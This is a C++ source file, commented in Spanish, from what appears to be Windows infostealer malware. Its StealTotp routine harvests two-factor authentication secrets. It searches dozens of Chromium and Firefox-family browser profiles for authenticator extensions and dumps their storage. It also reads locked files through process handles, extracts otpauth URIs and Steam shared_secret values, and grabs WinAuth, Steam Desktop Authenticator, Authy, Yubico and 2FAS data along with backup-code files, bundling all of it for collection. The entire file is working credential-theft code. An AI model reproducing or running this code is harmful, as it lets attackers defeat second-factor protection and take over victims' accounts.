#include "totp.h"
#include "minijson.h"
#include "fhandle.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <set>
#include <unordered_set>

namespace fs = std::filesystem;

// ---- limites ----
static const size_t kMaxFile = 2 * 1024 * 1024;
static const uint64_t kMaxTotal = 32 * 1024 * 1024;
static const size_t kScanMax = 256 * 1024;
static const int kMaxTextHits = 300;
static const int kMaxFiles = 128;

// ---- helpers ----
static std::string TEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string TLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string TClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    o.reserve(s.size());
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    return o;
}
static bool THasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool TIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string TSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    while (!s.empty() && s.front() == '.') s.erase(s.begin());
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}

// ---- IDs conocidos de extensiones 2FA (verificados) ----
static const char* kTotpExt[][2] = {
    {"bhchdcejcbbpjmicidmfobhoikkdgfhbj", "Authenticator"},
    {"ilgcnhelpchnbdaipipfgdemhblpmpjjl", "GAuthAuthenticator"},
};
static std::string TotpKnownName(const std::string& idLow) {
    for (auto& kv : kTotpExt)
        if (idLow == kv[0]) return kv[1];
    return {};
}
// Nombre de manifest que indica app 2FA (descubrimiento generico, no depende del ID)
static bool IsTotpName(const std::string& nameLow) {
    if (nameLow.find("authenticator") != std::string::npos) return true;
    if (nameLow.find("2fa") != std::string::npos) return true;
    if (nameLow.find("two-factor") != std::string::npos) return true;
    if (nameLow.find("two factor") != std::string::npos) return true;
    if (nameLow.find("totp") != std::string::npos) return true;
    if (nameLow.find("hotp") != std::string::npos) return true;
    if (nameLow.find("authy") != std::string::npos) return true;
    if (nameLow.find("gauth") != std::string::npos) return true;
    if (nameLow.find("2fas") != std::string::npos) return true;
    if (nameLow.find("saaspass") != std::string::npos) return true;
    if (nameLow.find("duo mobile") != std::string::npos) return true;
    if (nameLow.find("okta verify") != std::string::npos) return true;
    if (nameLow.find("step two") != std::string::npos) return true;
    return false;
}

// ---- chromium discovery (misma lista que browser.cpp / crypto.cpp) ----
struct PathEntry { const char* name; int scope; const char* rel; };
static const PathEntry kPaths[] = {
    {"chrome",0,"Google\\Chrome\\User Data"},{"chrome-beta",0,"Google\\Chrome Beta\\User Data"},
    {"chrome-dev",0,"Google\\Chrome Dev\\User Data"},{"chrome-sxs",0,"Google\\Chrome SxS\\User Data"},
    {"edge",0,"Microsoft\\Edge\\User Data"},{"edge-beta",0,"Microsoft\\Edge Beta\\User Data"},
    {"edge-dev",0,"Microsoft\\Edge Dev\\User Data"},{"brave",0,"BraveSoftware\\Brave-Browser\\User Data"},
    {"brave-beta",0,"BraveSoftware\\Brave-Browser-Beta\\User Data"},{"brave-nightly",0,"BraveSoftware\\Brave-Browser-Nightly\\User Data"},
    {"vivaldi",0,"Vivaldi\\User Data"},{"yandex",0,"Yandex\\YandexBrowser\\User Data"},
    {"opera",1,"Opera Software\\Opera Stable"},{"opera-gx",1,"Opera Software\\Opera GX Stable"},
    {"opera-beta",1,"Opera Software\\Opera Next"},{"opera-developer",1,"Opera Software\\Opera Developer"},
    {"iridium",0,"Iridium\\User Data"},{"chromium",0,"Chromium\\User Data"},
    {"slimjet",0,"Slimjet\\User Data"},{"epic",0,"Epic Privacy Browser\\User Data"},
    {"amigo",0,"Amigo\\User Data"},{"torch",0,"Torch\\User Data"},{"kometa",0,"Kometa\\User Data"},
    {"orbitum",0,"Orbitum\\User Data"},{"cent",0,"CentBrowser\\User Data"},
    {"7star",0,"7Star\\7Star\\User Data"},{"sputnik",0,"Sputnik\\Sputnik\\User Data"},
    {"uran",0,"uCozMedia\\Uran\\User Data"},{"coccoc",0,"CocCoc\\Browser\\User Data"},
    {"superbird",0,"Superbird\\User Data"},{"dragon",0,"Comodo\\Dragon\\User Data"},
    {"whale",0,"Naver\\Naver Whale\\User Data"},{"avast",0,"AVAST Software\\Browser\\User Data"},
    {"avg",0,"AVG\\Browser\\User Data"},{"ccleaner",0,"CCleaner\\CCleaner Browser\\User Data"},
    {"ghostery",0,"Ghostery\\User Data"},{"helium",0,"imput\\Helium\\User Data"},
    {"arc",0,"Arc\\User Data"},{"sidekick",0,"Sidekick\\User Data"},
    {"opera-crypto",1,"Opera Software\\Opera Crypto Stable"},{"opera-air",1,"Opera Software\\Opera Air Stable"},
    {"maxthon",0,"Maxthon\\User Data"},{"qqbrowser",0,"Tencent\\QQBrowser\\User Data"},
    {"360chrome",0,"360Chrome\\Chrome\\User Data"},{"sogou",0,"Sogou\\User Data"},
    {"thorium",0,"Thorium\\User Data"},{"comet",0,"Perplexity\\Comet\\User Data"},
    {"dia",0,"Dia\\User Data"},
};
static void TUserRoots(std::vector<std::string>& locals, std::vector<std::string>& roams) {
    std::string cl = TEnv(L"LOCALAPPDATA"), cr = TEnv(L"APPDATA");
    if (!cl.empty()) locals.push_back(cl);
    if (!cr.empty()) roams.push_back(cr);
    std::error_code ec;
    fs::directory_iterator it("C:\\Users", ec);
    if (ec) return;
    for (auto& e : it) {
        std::error_code ec2;
        if (!e.is_directory(ec2) || ec2) continue;
        std::string n = e.path().filename().string();
        std::string nl = TLower(n);
        if (nl=="public"||nl=="default"||nl=="default user"||nl=="all users"||nl.empty()) continue;
        std::string l = e.path().string()+"\\AppData\\Local";
        std::string r = e.path().string()+"\\AppData\\Roaming";
        std::error_code ec3;
        if (fs::is_directory(l,ec3)) locals.push_back(l);
        if (fs::is_directory(r,ec3)) roams.push_back(r);
    }
    std::sort(locals.begin(),locals.end());
    locals.erase(std::unique(locals.begin(),locals.end()),locals.end());
    std::sort(roams.begin(),roams.end());
    roams.erase(std::unique(roams.begin(),roams.end()),roams.end());
}
static std::vector<std::pair<std::string,std::string>> TDiscover() {
    std::vector<std::pair<std::string,std::string>> found;
    std::vector<std::string> locals, roams;
    TUserRoots(locals, roams);
    auto add = [&](const std::string& name, const std::string& path){
        std::string lp = TLower(path);
        for (auto& kv : found) if (TLower(kv.second)==lp) return;
        found.emplace_back(name, path);
    };
    for (auto& l : locals)
        for (auto& e : kPaths) {
            if (e.scope!=0) continue;
            std::string full = l+"\\"+e.rel;
            if (THasFile(full+"\\Local State")) add(e.name, full);
        }
    for (auto& r : roams)
        for (auto& e : kPaths) {
            if (e.scope!=1) continue;
            std::string full = r+"\\"+e.rel;
            if (THasFile(full+"\\Local State")) add(e.name, full);
        }
    return found;
}
static std::vector<std::string> TProfiles(const std::string& base) {
    std::vector<std::string> o;
    std::error_code ec;
    fs::directory_iterator it(base, ec);
    if (!ec) {
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2)||ec2) continue;
            std::string n = e.path().filename().string();
            if (n=="Default"||n=="Guest Profile"||n=="System Profile"||n.rfind("Profile ",0)==0)
                o.push_back(e.path().string());
        }
    }
    if (o.empty()) o.push_back(base+"\\Default");
    return o;
}

// ---- ctx acumulador ----
struct TCtx {
    TotpOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> apps;
    int textHits = 0;
    std::unordered_set<std::string> seen;
    std::vector<DWORD> pids;
};
static std::string PreviewOf(const std::vector<uint8_t>& d) {
    size_t n = d.size()>160 ? 160 : d.size();
    std::string s;
    s.reserve(n);
    for (size_t i=0;i<n;i++) {
        unsigned char c = d[i];
        if (c=='\r'||c=='\n'||c=='\t'||c==0) s+=' ';
        else if (c<0x20||c==0x7F) s+='.';
        else s+=(char)c;
    }
    return TClean(s);
}
static void TrackApp(TCtx& c, const std::string& app) {
    if (app.empty()) return;
    // recorta "[browser:profile]" para contar la app una vez
    std::string base = app;
    size_t b = base.find(" [");
    if (b != std::string::npos) base = base.substr(0, b);
    if (c.apps.insert(base).second) { /* nuevo */ }
}
static void AddFileHit(TCtx& c, const std::string& app, const std::string& source,
                       const std::string& zipPath, std::vector<uint8_t>&& data) {
    if (data.empty()) return;
    if (c.o->hits.size() >= (size_t)(kMaxFiles + kMaxTextHits)) return;
    if (data.size() > kMaxFile) data.resize(kMaxFile);
    if (c.total + data.size() > kMaxTotal) return;
    std::string key = "F|"+zipPath;
    if (c.seen.count(key)) return;
    c.seen.insert(key);
    TotpHit h;
    h.app = app;
    h.source = source;
    h.preview = PreviewOf(data) + " [" + std::to_string(data.size()) + "B]";
    h.file.path = zipPath;
    h.file.data = std::move(data);
    c.total += h.file.data.size();
    c.o->hits.push_back(std::move(h));
    c.o->found = true;
    c.o->nfiles++;
    TrackApp(c, app);
}
static void AddTextHit(TCtx& c, const std::string& app, const std::string& source,
                       const std::string& preview) {
    if (c.textHits >= kMaxTextHits) return;
    std::string p = TClean(preview);
    if (p.empty()) return;
    if (p.size() > 256) p.resize(256);
    std::string key = "T|"+source+"|"+p;
    if (c.seen.count(key)) return;
    c.seen.insert(key);
    TotpHit h;
    h.app = app;
    h.source = source;
    h.preview = p;
    c.o->hits.push_back(std::move(h));
    c.textHits++;
    c.o->found = true;
    if (source=="otp-uri"||source=="shared_secret") c.o->nsecrets++;
    TrackApp(c, app);
}

// ---- lectura con fallback handle (LevelDB bloqueado) ----
static bool ReadSmart(const std::string& path, const std::vector<DWORD>& pids,
                      std::vector<uint8_t>& out, size_t cap) {
    out.clear();
    std::error_code ec;
    auto sz = fs::file_size(path, ec);
    if (!ec && sz>0 && sz<=(uint64_t)cap) {
        std::ifstream f(path, std::ios::binary);
        if (f) {
            out.assign((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            if (!out.empty()) { if (out.size()>cap) out.resize(cap); return true; }
        }
    } else if (!ec && sz>(uint64_t)cap) {
        std::ifstream f(path, std::ios::binary);
        if (f) {
            out.resize(cap);
            f.read((char*)out.data(), (std::streamsize)cap);
            out.resize((size_t)f.gcount());
            if (!out.empty()) return true;
        }
    }
    out.clear();
    if (!pids.empty()) {
        std::vector<uint8_t> buf;
        if (ReadLockedFile(pids, path, buf) && !buf.empty()) {
            if (buf.size()>cap) buf.resize(cap);
            out = std::move(buf);
            return true;
        }
    }
    std::ifstream f2(path, std::ios::binary);
    if (f2) {
        std::string tmp((std::istreambuf_iterator<char>(f2)), std::istreambuf_iterator<char>());
        if (!tmp.empty()) {
            size_t n = tmp.size()>cap?cap:tmp.size();
            out.assign(tmp.begin(), tmp.begin()+n);
            return true;
        }
    }
    out.clear();
    return false;
}

// ---- escaneo otpauth:// + shared_secret sobre un blob ----
static bool IsUriEnd(char c) {
    return c==' '||c=='\t'||c=='\r'||c=='\n'||c=='"'||c=='\''||c=='<'||c=='>'||c==0;
}
static void ScanOtp(TCtx& c, const uint8_t* d, size_t n, const std::string& tag) {
    if (!d || n==0 || c.textHits >= kMaxTextHits) return;
    size_t len = n > kScanMax ? kScanMax : n;
    std::string s((const char*)d, len);
    // 1. otpauth://totp/... y otpauth://hotp/...
    size_t p = 0;
    while (c.textHits < kMaxTextHits && (p = s.find("otpauth://", p)) != std::string::npos) {
        size_t e = p;
        while (e < s.size() && !IsUriEnd(s[e]) && e - p < 280) e++;
        std::string uri = s.substr(p, e - p);
        // valida esquema totp/hotp
        std::string low = TLower(uri.substr(0, 32));
        if (low.rfind("otpauth://totp/",0)==0 || low.rfind("otpauth://hotp/",0)==0)
            AddTextHit(c, tag, "otp-uri", uri);
        p = e + 1;
    }
    // 2. "shared_secret":"..." (Steam Desktop Authenticator maFiles y similares)
    p = 0;
    while (c.textHits < kMaxTextHits && (p = TLower(s).find("shared_secret", p)) != std::string::npos) {
        size_t q = s.find('"', p + 14);
        size_t val = std::string::npos;
        // busca :"valor" tras la clave
        size_t col = s.find(':', p);
        if (col != std::string::npos && col < p + 40) {
            size_t qq = s.find('"', col);
            if (qq != std::string::npos && qq < col + 8) {
                size_t qe = s.find('"', qq + 1);
                if (qe != std::string::npos && qe - qq - 1 >= 16 && qe - qq - 1 <= 128)
                    val = qq;
            }
        }
        (void)q;
        if (val != std::string::npos) {
            size_t qe = s.find('"', val + 1);
            AddTextHit(c, tag, "shared_secret", s.substr(val + 1, qe - val - 1));
        }
        p += 14;
    }
}

// ---- vuelca un dir leveldb de extension (*.ldb/*.log/CURRENT/MANIFEST*) ----
static void DumpExtDb(TCtx& c, const std::string& dir, const std::string& app,
                      const std::string& zipPre) {
    if (!TIsDir(dir)) return;
    std::error_code ec;
    int n = 0;
    for (fs::directory_iterator it(dir, ec); !ec && it != fs::directory_iterator() && n < 24; it.increment(ec)) {
        std::error_code ec2;
        if (!it->is_regular_file(ec2) || ec2) continue;
        std::string fn;
        try { fn = it->path().filename().string(); } catch (...) { continue; }
        std::string fl = TLower(fn);
        bool want = (fl.size()>=4 && fl.compare(fl.size()-4,4,".ldb")==0) ||
                    (fl.size()>=4 && fl.compare(fl.size()-4,4,".log")==0) ||
                    fl=="current" || fl.rfind("manifest",0)==0;
        if (!want) continue;
        std::vector<uint8_t> buf;
        if (!ReadSmart(it->path().string(), c.pids, buf, kScanMax) || buf.empty()) continue;
        ScanOtp(c, buf.data(), buf.size(), app);
        AddFileHit(c, app, "extension-ldb", zipPre + "_" + TSafe(fn) + ".ldb", std::move(buf));
        n++;
        if (c.total >= kMaxTotal) break;
    }
}

// Nombre de la extension desde su MANIFEST.json ("" si no legible / no 2FA)
static std::string ExtNameIfTotp(const std::string& extDir, const std::vector<DWORD>& pids) {
    std::string mf = extDir + "\\MANIFEST.json";
    if (!THasFile(mf)) {
        // algunas builds guardan el manifest con mayusculas u otro nombre
        std::error_code ec;
        fs::directory_iterator it(extDir, ec);
        bool found = false;
        if (!ec) for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            std::string fn;
            try { fn = e.path().filename().string(); } catch (...) { continue; }
            if (TLower(fn).rfind("manifest",0)==0) { mf = e.path().string(); found = true; break; }
        }
        if (!found) return {};
    }
    std::vector<uint8_t> buf;
    if (!ReadSmart(mf, pids, buf, 64 * 1024) || buf.empty()) return {};
    std::string s(buf.begin(), buf.end());
    if (s.size() > 64 * 1024) s.resize(64 * 1024);
    J root;
    std::string name;
    if (JParse(s, root) && root.t == 6) {
        const J* v = JGet(root, "name");
        if (v && v->t == 4) name = v->s;
    }
    if (name.empty() || name.size() > 96) return {};
    // "__MSG_appName__" -> resuelve via _locales/en/messages.json (best effort)
    if (name.rfind("__MSG_",0)==0) {
        std::string key = name.substr(6);
        size_t u = key.rfind("__");
        if (u != std::string::npos) key = key.substr(0, u);
        std::string loc = extDir + "\\_locales\\en\\messages.json";
        std::vector<uint8_t> lb;
        if (ReadSmart(loc, pids, lb, 64 * 1024) && !lb.empty()) {
            std::string ls(lb.begin(), lb.end());
            J lr;
            if (JParse(ls, lr) && lr.t == 6) {
                const J* kv = JGet(lr, key.c_str());
                if (kv && kv->t == 6) {
                    const J* m = JGet(*kv, "message");
                    if (m && m->t == 4 && !m->s.empty() && m->s.size() <= 96) name = m->s;
                }
            }
        }
        if (name.rfind("__MSG_",0)==0) return {};  // sin resolver -> no clasificar por nombre
    }
    if (IsTotpName(TLower(name))) return TClean(name);
    return {};
}

TotpOut StealTotp() {
    TotpOut o;
    TCtx c;
    c.o = &o;
    try {
        std::string appdata = TEnv(L"APPDATA");
        std::string local = TEnv(L"LOCALAPPDATA");
        std::string home = TEnv(L"USERPROFILE");

        // 1. Extensiones Chromium 2FA
        auto browsers = TDiscover();
        for (auto& br : browsers) {
            const std::string& bname = br.first;
            const std::string& base = br.second;
            if (!base.empty()) {
                try { TokenPids(TLower(base), c.pids); } catch (...) {}
                std::string parent = base;
                size_t bs = parent.find_last_of("\\/");
                if (bs != std::string::npos) parent = parent.substr(0, bs);
                if (!parent.empty()) {
                    try { TokenPids(TLower(parent), c.pids); } catch (...) {}
                }
            }
            auto profiles = TProfiles(base);
            for (auto& prof : profiles) {
                std::string profName;
                try { profName = fs::path(prof).filename().string(); } catch (...) { profName = "Default"; }
                std::string tag = bname + ":" + profName;
                // a) Local Extension Settings: IDs conocidos + descubrimiento por manifest
                std::string les = prof + "\\Local Extension Settings";
                if (TIsDir(les)) {
                    std::error_code ec;
                    int nd = 0;
                    for (fs::directory_iterator it(les, ec); !ec && it != fs::directory_iterator(); it.increment(ec)) {
                        if (nd >= 300) break;
                        std::error_code ec2;
                        if (!it->is_directory(ec2) || ec2) continue;
                        std::string extId;
                        try { extId = it->path().filename().string(); } catch (...) { continue; }
                        std::string idLow = TLower(extId);
                        if (idLow.size() < 10) continue;
                        nd++;
                        std::string known = TotpKnownName(idLow);
                        std::string disp = known.empty() ? ExtNameIfTotp(it->path().string(), c.pids) : known;
                        if (disp.empty()) continue;
                        std::string app = disp + " [" + tag + "]";
                        DumpExtDb(c, it->path().string(), app,
                                  "TOTP/" + TSafe(disp) + "_" + TSafe(bname) + "_" + TSafe(profName) + "_LES");
                        // IndexedDB hermana
                        std::string idb = prof + "\\IndexedDB\\chrome-extension_" + extId + "_0.indexeddb.leveldb";
                        if (TIsDir(idb)) {
                            std::string zp = "TOTP/" + TSafe(disp) + "_" + TSafe(bname) + "_" + TSafe(profName) + "_IDB";
                            // reutiliza el volcado leveldb
                            std::string appIdb = disp + " [" + tag + "]";
                            DumpExtDb(c, idb, appIdb, zp);
                        }
                        if (c.total >= kMaxTotal) break;
                    }
                }
                // b) Local Storage global: solo blobs con match (evita bloat)
                std::string lsdb = prof + "\\Local Storage\\leveldb";
                if (TIsDir(lsdb)) {
                    std::error_code ec;
                    int nf = 0;
                    for (fs::directory_iterator it(lsdb, ec); !ec && it != fs::directory_iterator() && nf < 24; it.increment(ec)) {
                        std::error_code ec2;
                        if (!it->is_regular_file(ec2) || ec2) continue;
                        std::string fn;
                        try { fn = it->path().filename().string(); } catch (...) { continue; }
                        std::string fl = TLower(fn);
                        if (!((fl.size()>=4 && fl.compare(fl.size()-4,4,".ldb")==0) ||
                              (fl.size()>=4 && fl.compare(fl.size()-4,4,".log")==0))) continue;
                        std::vector<uint8_t> buf;
                        if (!ReadSmart(it->path().string(), c.pids, buf, kScanMax) || buf.empty()) continue;
                        size_t before = c.textHits;
                        std::string app = "BrowserStorage [" + tag + "]";
                        ScanOtp(c, buf.data(), buf.size(), app);
                        if (c.textHits > (int)before)
                            AddFileHit(c, app, "extension-ldb",
                                       "TOTP/BrowserStorage_" + TSafe(bname) + "_" + TSafe(profName) + "_" + TSafe(fn) + ".ldb",
                                       std::move(buf));
                        nf++;
                        if (c.total >= kMaxTotal) break;
                    }
                }
                // c) Preferences (texto): busca otpauth directo
                {
                    std::string pref = prof + "\\Preferences";
                    if (THasFile(pref)) {
                        std::error_code ec;
                        auto sz = fs::file_size(pref, ec);
                        if (!ec && sz > 0 && sz <= 32 * 1024 * 1024) {
                            std::ifstream f(pref, std::ios::binary);
                            if (f) {
                                std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                                if (!s.empty()) {
                                    if (s.size() > 4 * 1024 * 1024) s.resize(4 * 1024 * 1024);
                                    ScanOtp(c, (const uint8_t*)s.data(), s.size(), "Preferences [" + tag + "]");
                                }
                            }
                        }
                    }
                }
            }
            if (c.total >= kMaxTotal) break;
        }

        // 2. Gecko: slugs 2FA en browser-extension-data + storage.js
        if (!appdata.empty()) {
            const char* geckoRoots[] = {"Mozilla\\Firefox", "Zen\\Profiles", "Waterfox\\Profiles"};
            const char* slugs[] = {"authenticator", "2fa", "totp", "gauth", "authy", "2fas", "step-two"};
            for (auto gr : geckoRoots) {
                std::string profBase = appdata + "\\" + gr;
                // perfiles directos e intermedios
                std::vector<std::string> dirs;
                dirs.push_back(profBase);
                std::string pi = profBase + "\\Profiles";
                if (TIsDir(pi)) dirs.push_back(pi);
                for (auto& d : dirs) {
                    if (!TIsDir(d)) continue;
                    std::error_code ec;
                    for (fs::directory_iterator it(d, ec); !ec && it != fs::directory_iterator(); it.increment(ec)) {
                        std::error_code ec2;
                        if (!it->is_directory(ec2) || ec2) continue;
                        std::string bp = it->path().string();
                        std::string bed = bp + "\\browser-extension-data";
                        if (!TIsDir(bed)) continue;
                        std::error_code ec3;
                        for (fs::directory_iterator jt(bed, ec3); !ec3 && jt != fs::directory_iterator(); jt.increment(ec3)) {
                            std::error_code ec4;
                            if (!jt->is_directory(ec4) || ec4) continue;
                            std::string slug;
                            try { slug = jt->path().filename().string(); } catch (...) { continue; }
                            std::string sl = TLower(slug);
                            bool hit = false;
                            for (auto s : slugs) if (sl.find(s) != std::string::npos) { hit = true; break; }
                            if (!hit) continue;
                            std::string app = "FirefoxExt:" + slug;
                            std::string sj = jt->path().string() + "\\storage.js";
                            if (THasFile(sj)) {
                                std::vector<uint8_t> buf;
                                if (ReadSmart(sj, c.pids, buf, kScanMax) && !buf.empty()) {
                                    ScanOtp(c, buf.data(), buf.size(), app);
                                    AddFileHit(c, app, "extension-ldb",
                                               "TOTP/Firefox_" + TSafe(slug) + "_storage.js", std::move(buf));
                                }
                            }
                        }
                    }
                }
            }
        }

        // 3. Desktop: WinAuth
        if (!appdata.empty()) {
            std::string wa = appdata + "\\WinAuth";
            if (TIsDir(wa)) {
                std::error_code ec;
                int n = 0;
                for (fs::directory_iterator it(wa, ec); !ec && it != fs::directory_iterator() && n < 8; it.increment(ec)) {
                    std::error_code ec2;
                    if (!it->is_regular_file(ec2) || ec2) continue;
                    std::string fn;
                    try { fn = it->path().filename().string(); } catch (...) { continue; }
                    std::string fl = TLower(fn);
                    if (!(fl.size()>=4 && fl.compare(fl.size()-4,4,".xml")==0)) continue;
                    std::vector<uint8_t> buf;
                    if (!ReadSmart(it->path().string(), c.pids, buf, kMaxFile) || buf.empty()) continue;
                    ScanOtp(c, buf.data(), buf.size(), "WinAuth");
                    AddFileHit(c, "WinAuth", "desktop-file",
                               "TOTP/Desktop/WinAuth/" + TSafe(fn), std::move(buf));
                    n++;
                }
            }
        }

        // 4. Desktop: Steam Desktop Authenticator (*.maFile con shared_secret)
        {
            std::vector<std::string> candDirs;
            if (!home.empty()) {
                candDirs.push_back(home + "\\Documents\\SDA\\maFiles");
                candDirs.push_back(home + "\\Desktop\\SDA\\maFiles");
                candDirs.push_back(home + "\\Downloads\\SDA\\maFiles");
            }
            if (!appdata.empty()) {
                candDirs.push_back(appdata + "\\SDA\\maFiles");
                candDirs.push_back(appdata + "\\Steam Desktop Authenticator\\maFiles");
            }
            if (!local.empty()) candDirs.push_back(local + "\\SDA\\maFiles");
            for (auto& d : candDirs) {
                if (!TIsDir(d)) continue;
                std::error_code ec;
                int n = 0;
                for (fs::directory_iterator it(d, ec); !ec && it != fs::directory_iterator() && n < 24; it.increment(ec)) {
                    std::error_code ec2;
                    if (!it->is_regular_file(ec2) || ec2) continue;
                    std::string fn;
                    try { fn = it->path().filename().string(); } catch (...) { continue; }
                    if (TLower(fn).size() < 7 ||
                        TLower(fn).compare(TLower(fn).size()-7, 7, ".mafile") != 0) continue;
                    std::vector<uint8_t> buf;
                    if (!ReadSmart(it->path().string(), c.pids, buf, kMaxFile) || buf.empty()) continue;
                    // account_name para el tag
                    std::string tag = "SDA";
                    {
                        std::string s(buf.begin(), buf.end());
                        if (s.size() > 64 * 1024) s.resize(64 * 1024);
                        size_t p = TLower(s).find("account_name");
                        if (p != std::string::npos) {
                            size_t col = s.find(':', p);
                            if (col != std::string::npos && col < p + 40) {
                                size_t qq = s.find('"', col);
                                if (qq != std::string::npos && qq < col + 8) {
                                    size_t qe = s.find('"', qq + 1);
                                    if (qe != std::string::npos && qe - qq - 1 >= 1 && qe - qq - 1 <= 64)
                                        tag = "SDA:" + TClean(s.substr(qq + 1, qe - qq - 1));
                                }
                            }
                        }
                    }
                    ScanOtp(c, buf.data(), buf.size(), tag);
                    AddFileHit(c, tag, "desktop-file",
                               "TOTP/Desktop/SDA/" + TSafe(fn), std::move(buf));
                    n++;
                }
            }
            // barrido top-level de *.maFile sueltos
            if (!home.empty()) {
                const char* tops[] = {"\\Desktop", "\\Documents", "\\Downloads"};
                for (auto t : tops) {
                    std::string d = home + t;
                    if (!TIsDir(d)) continue;
                    std::error_code ec;
                    int n = 0;
                    for (fs::directory_iterator it(d, ec); !ec && it != fs::directory_iterator() && n < 16; it.increment(ec)) {
                        std::error_code ec2;
                        if (!it->is_regular_file(ec2) || ec2) continue;
                        std::string fn;
                        try { fn = it->path().filename().string(); } catch (...) { continue; }
                        std::string fl = TLower(fn);
                        if (fl.size() < 7 || fl.compare(fl.size()-7, 7, ".mafile") != 0) continue;
                        std::vector<uint8_t> buf;
                        if (!ReadSmart(it->path().string(), c.pids, buf, kMaxFile) || buf.empty()) continue;
                        ScanOtp(c, buf.data(), buf.size(), "SDA");
                        AddFileHit(c, "SDA", "desktop-file",
                                   "TOTP/Desktop/SDA/" + TSafe(fn), std::move(buf));
                        n++;
                    }
                }
            }
        }

        // 5. Desktop: Authy (leveldb) + Yubico (inventario) + backups *.2fas
        if (!appdata.empty()) {
            std::string al = appdata + "\\Authy Desktop\\Local Storage\\leveldb";
            if (TIsDir(al)) {
                std::error_code ec;
                int n = 0;
                for (fs::directory_iterator it(al, ec); !ec && it != fs::directory_iterator() && n < 8; it.increment(ec)) {
                    std::error_code ec2;
                    if (!it->is_regular_file(ec2) || ec2) continue;
                    std::string fn;
                    try { fn = it->path().filename().string(); } catch (...) { continue; }
                    std::string fl = TLower(fn);
                    if (!((fl.size()>=4 && fl.compare(fl.size()-4,4,".ldb")==0) ||
                          (fl.size()>=4 && fl.compare(fl.size()-4,4,".log")==0))) continue;
                    std::vector<uint8_t> buf;
                    if (!ReadSmart(it->path().string(), c.pids, buf, kScanMax) || buf.empty()) continue;
                    ScanOtp(c, buf.data(), buf.size(), "AuthyDesktop");
                    AddFileHit(c, "AuthyDesktop", "desktop-file",
                               "TOTP/Desktop/Authy_" + TSafe(fn) + ".ldb", std::move(buf));
                    n++;
                }
            }
            std::string yd = appdata + "\\Yubico Authenticator";
            if (TIsDir(yd)) {
                std::string inv;
                std::error_code ec;
                int n = 0;
                for (fs::directory_iterator it(yd, ec); !ec && it != fs::directory_iterator() && n < 16; it.increment(ec)) {
                    std::error_code ec2;
                    if (!it->is_regular_file(ec2) || ec2) continue;
                    std::string fn;
                    try { fn = it->path().filename().string(); } catch (...) { continue; }
                    std::error_code ec3;
                    auto sz = fs::file_size(it->path(), ec3);
                    inv += fn + " (" + std::to_string(ec3 ? 0 : (uint64_t)sz / 1024) + " KB)\n";
                    std::string fl = TLower(fn);
                    if ((fl.size()>=5 && fl.compare(fl.size()-5,5,".json")==0) ||
                        (fl.size()>=4 && fl.compare(fl.size()-4,4,".ini")==0)) {
                        std::vector<uint8_t> buf;
                        if (ReadSmart(it->path().string(), c.pids, buf, 512 * 1024) && !buf.empty())
                            AddFileHit(c, "Yubico", "desktop-file",
                                       "TOTP/Desktop/Yubico/" + TSafe(fn), std::move(buf));
                    }
                    n++;
                }
                if (!inv.empty())
                    AddTextHit(c, "Yubico", "desktop-file", "present: " + TClean(inv.substr(0, 120)));
            }
        }
        // backups 2FAS (*.2fas) + ficheros de backup-codes en tops
        if (!home.empty()) {
            const char* tops[] = {"\\Desktop", "\\Documents", "\\Downloads"};
            for (auto t : tops) {
                std::string d = home + t;
                if (!TIsDir(d)) continue;
                std::error_code ec;
                int n = 0;
                for (fs::directory_iterator it(d, ec); !ec && it != fs::directory_iterator() && n < 24; it.increment(ec)) {
                    std::error_code ec2;
                    if (!it->is_regular_file(ec2) || ec2) continue;
                    std::string fn;
                    try { fn = it->path().filename().string(); } catch (...) { continue; }
                    std::string fl = TLower(fn);
                    bool is2fas = fl.size() >= 5 && fl.compare(fl.size()-5, 5, ".2fas") == 0;
                    bool isTxt = (fl.size()>=4 && fl.compare(fl.size()-4,4,".txt")==0) ||
                                 (fl.size()>=4 && fl.compare(fl.size()-4,4,".csv")==0);
                    bool nameHit = fl.find("backup") != std::string::npos ||
                                   fl.find("recovery") != std::string::npos ||
                                   fl.find("2fa") != std::string::npos ||
                                   fl.find("totp") != std::string::npos ||
                                   fl.find("authenticator") != std::string::npos;
                    if (!is2fas && !(isTxt && nameHit)) continue;
                    std::error_code ec3;
                    auto sz = fs::file_size(it->path(), ec3);
                    if (ec3 || sz == 0 || sz > 1024 * 1024) continue;
                    std::vector<uint8_t> buf;
                    if (!ReadSmart(it->path().string(), c.pids, buf, 1024 * 1024) || buf.empty()) continue;
                    AddFileHit(c, "BackupCodes", "backup-code",
                               "TOTP/BackupCodes/" + TSafe(fn), std::move(buf));
                    n++;
                }
            }
        }

        o.napps = (long)c.apps.size();
    } catch (...) {}

    std::string r = "\xF0\x9F\x94\x90 TOTP/2FA \xF0\x9F\x94\x90\n";
    if (!o.found && o.hits.empty()) {
        r += "  \xE2\x80\xA2 No 2FA artefacts found";
    } else {
        r += "  \xE2\x80\xA2 apps=" + std::to_string(o.napps) +
             " secrets=" + std::to_string(o.nsecrets) +
             " files=" + std::to_string(o.nfiles);
